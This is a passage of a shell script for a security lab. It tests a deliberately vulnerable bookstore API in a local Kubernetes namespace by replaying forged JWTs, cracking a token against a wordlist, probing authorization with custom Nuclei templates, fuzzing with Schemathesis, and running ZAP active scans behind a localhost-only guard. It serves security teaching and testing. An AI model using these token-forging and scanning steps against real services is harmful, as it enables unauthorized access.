kubectl -n p18-07-api rollout restart deployment/api-legacy
kubectl -n p18-07-api rollout status deployment/api-legacy --timeout=180s
CMD
kill "$pf_legacy" >/dev/null 2>&1
kubectl -n "$NS" port-forward svc/api-legacy 18083:8080 >/dev/null 2>&1 &
pids="$pids $!"
curl -s --fail --retry 30 --retry-delay 1 --retry-all-errors --output /dev/null "$LEGACY/healthz"
run <<'CMD'
echo "token signed with the old secret: $(req -H "Authorization: Bearer $FORGED" $LEGACY/api/me)"
FRESH=$($PY hs256 alice "$NEWSECRET")
echo "token signed with the new secret: $(req -H "Authorization: Bearer $FRESH" $LEGACY/api/me)"
$PY crack "$FRESH" words.txt
CMD

echo '## part 6: Nuclei, with templates written for this API'
cat >tpl/admin-function-open.yaml <<'YAML'
id: bookstore-admin-function-open
info:
  name: Admin function reachable with an ordinary customer token
  author: lab
  severity: high
  tags: lab,bfla
http:
  - method: GET
    path:
      - "{{BaseURL}}/api/admin/orders"
    headers:
      Authorization: "Bearer {{token}}"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - '"owner"'
YAML
cat >tpl/unbounded-page-size.yaml <<'YAML'
id: bookstore-unbounded-page-size
info:
  name: Page size parameter has no upper bound
  author: lab
  severity: medium
  tags: lab,resource-consumption
http:
  - method: GET
    path:
      - "{{BaseURL}}/api/books?limit=100000"
    headers:
      Authorization: "Bearer {{token}}"
    matchers:
      - type: dsl
        dsl:
          - "status_code == 200 && len(body) > 1000000"
YAML
cat >tpl/definition-open.yaml <<'YAML'
id: bookstore-definition-open
info:
  name: API definition served without authentication
  author: lab
  severity: info
  tags: lab,inventory
http:
  - method: GET
    path:
      - "{{BaseURL}}/openapi.json"
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200
      - type: word
        part: body
        words:
          - '"openapi"'
YAML
echo '## step 25: one template, as written'
run <<'CMD'
cat tpl/admin-function-open.yaml
CMD
echo '## step 26: deliberate: the templates against the weak build, with alice'"'"'s token'
run <<'CMD'
./nuclei -u $WEAK -t tpl -var token=$ALICE -duc -ni -nc -rl 20 -silent 2>&1 | sort
CMD
echo '## step 27: the same templates against the fixed build'
run <<'CMD'
./nuclei -u $FIXED -t tpl -var token=$ALICE -duc -ni -nc -rl 20 -silent 2>&1 | sort
CMD

echo '## part 7: Schemathesis, from the OpenAPI document, as alice and bob'
A_HDR="Bearer $ALICE"
B_HDR="Bearer $BOB"
jq -n --arg a "$A_HDR" --arg b "$B_HDR" '{auth: [{name: "alice", fixedHeaders: [{name: "Authorization", value: $a}]}, {name: "bob", fixedHeaders: [{name: "Authorization", value: $b}]}]}' >st/auth.json
cat >st/schemathesis.toml <<'TOML'
[auth.wfc]
path = "auth.json"
peers = ["alice", "bob"]
TOML
chmod -R a+rwX st
st_run() { # URL OUTFILE
  docker run --rm --network host -v "$work/st:/work" -w /work -e SCHEMATHESIS_COVERAGE=false "$ST_IMAGE" run "$1/openapi.json" --url "$1" --max-examples 50 --seed 1 --no-color >"$2" 2>&1
  echo "exit=$?"
}
echo '## step 28: the two-user configuration'
run <<'CMD'
cat st/schemathesis.toml
jq '.auth[] | {name, header: .fixedHeaders[0].name}' st/auth.json
CMD
echo '## step 29: deliberate: fuzz the weak build'
run <<'CMD'
st_run $WEAK st-weak.txt
sed -n '/^Failures:/,/^Seed:/p' st-weak.txt
CMD
echo '## step 30: the object-level failure, as Schemathesis reports it'
run <<'CMD'
grep -m1 -A5 '^- ST402' st-weak.txt
CMD
echo '## step 31: the same run against the fixed build'
run <<'CMD'
st_run $FIXED st-fixed.txt
sed -n '/^Test Phases:/,/^Seed:/p' st-fixed.txt
CMD

echo '## part 8: the ZAP Automation Framework, a plan as a file'
zap_plan() { # NAME TOKEN(optional)
  local name=$1 token=$2
  {
    cat <<YAML
env:
  contexts:
    - name: api
      urls:
        - ${WEAK}
      includePaths:
        - ${WEAK}.*
  parameters:
    failOnError: false
    failOnWarning: false
    progressToStdout: true
jobs:
YAML
    if [ -n "$token" ]; then
      cat <<YAML
  - type: replacer
    parameters:
      deleteAllRules: true
    rules:
      - description: bearer token for alice
        url: ${WEAK}.*
        matchType: req_header
        matchString: Authorization
        matchRegex: false
        replacementString: "Bearer ${token}"
YAML
    fi
    cat <<YAML
  - type: openapi
    parameters:
      apiUrl: ${WEAK}/openapi.json
      targetUrl: ${WEAK}
      context: api
  - type: passiveScan-wait
    parameters:
      maxDuration: 2
  - type: activeScan
    parameters:
      context: api
      maxRuleDurationInMins: 1
      maxScanDurationInMins: 4
      threadPerHost: 2
  - type: report
    parameters:
      template: traditional-json
      reportDir: ${work}/zap-out
      reportFile: ${name}
YAML
  } >"plan-${name}.yaml"
}
mkdir -p zap-out
zap_plan unauthenticated ""
zap_plan authenticated "$ALICE"
# ZAP attacks what it is pointed at, so it is pointed only at a local port-forward.
zap_guard() {
  case "$1" in
    http://127.0.0.1:*) echo "ok: $1 is a local port-forward to the lab" ;;
    *) echo "refused: $1 is not a local port-forward to the lab"; return 1 ;;
  esac
}
zap_alerts() { # NAME
  jq -r '.site[]?.alerts[]? | "\(.riskdesc) | \(.name) | \(.count)"' "zap-out/$1.json" | sort
  echo "alerts: $(jq '[.site[]?.alerts[]?] | length' "zap-out/$1.json")"
}
zap_run() { # NAME
  zap_guard "$WEAK" >/dev/null || return 1
  kubectl -n "$NS" logs deploy/api-weak >before.log 2>/dev/null
  timeout 900 "./ZAP_${ZAP_VERSION}/zap.sh" -cmd -silent -dir "$work/zap-home-$1" -autorun "$work/plan-$1.yaml" >"zap-$1.log" 2>&1
  echo "zap exit=$?"
  kubectl -n "$NS" logs deploy/api-weak >after.log 2>/dev/null
  tail -n +$(( $(wc -l <before.log) + 1 )) after.log | grep '"s":' | jq -r '.s' | sort | uniq -c | awk '{printf "%s x %s\n", $1, $2}'
}
echo '## step 32: the guard in front of every scan, and a target it refuses (deliberate)'
run <<'CMD'
zap_guard $WEAK
zap_guard http://app.example.com
CMD
echo '## step 33: the plan for the unauthenticated scan'
run <<'CMD'
sed "s#$work#<work>#" plan-unauthenticated.yaml
CMD
echo '## step 34: the authenticated plan differs by one job, a replacer that adds the Authorization header'
run <<'CMD'
diff plan-unauthenticated.yaml plan-authenticated.yaml | sed "s/Bearer [A-Za-z0-9._-]*/Bearer <alice's token>/"
CMD
echo '## step 35: deliberate: an active scan of the weak build with no credentials. Status codes the service answered:'
run <<'CMD'
zap_run unauthenticated
zap_alerts unauthenticated
CMD
echo '## step 36: deliberate: the same scan with alice'"'"'s token. Status codes the service answered:'
run <<'CMD'
zap_run authenticated
zap_alerts authenticated
CMD
echo '## step 37: does either report name an authorization flaw? (BOLA, BFLA and mass assignment were all live)'
run <<'CMD'
jq -r '.site[]?.alerts[]? | .name' zap-out/authenticated.json | grep -i -c -E 'authoriz|access control|IDOR|privilege|mass assign'
CMD

echo '## step 38: clean up'
run <<'CMD'
kubectl delete ns p18-07-api --ignore-not-found --wait=false
CMD
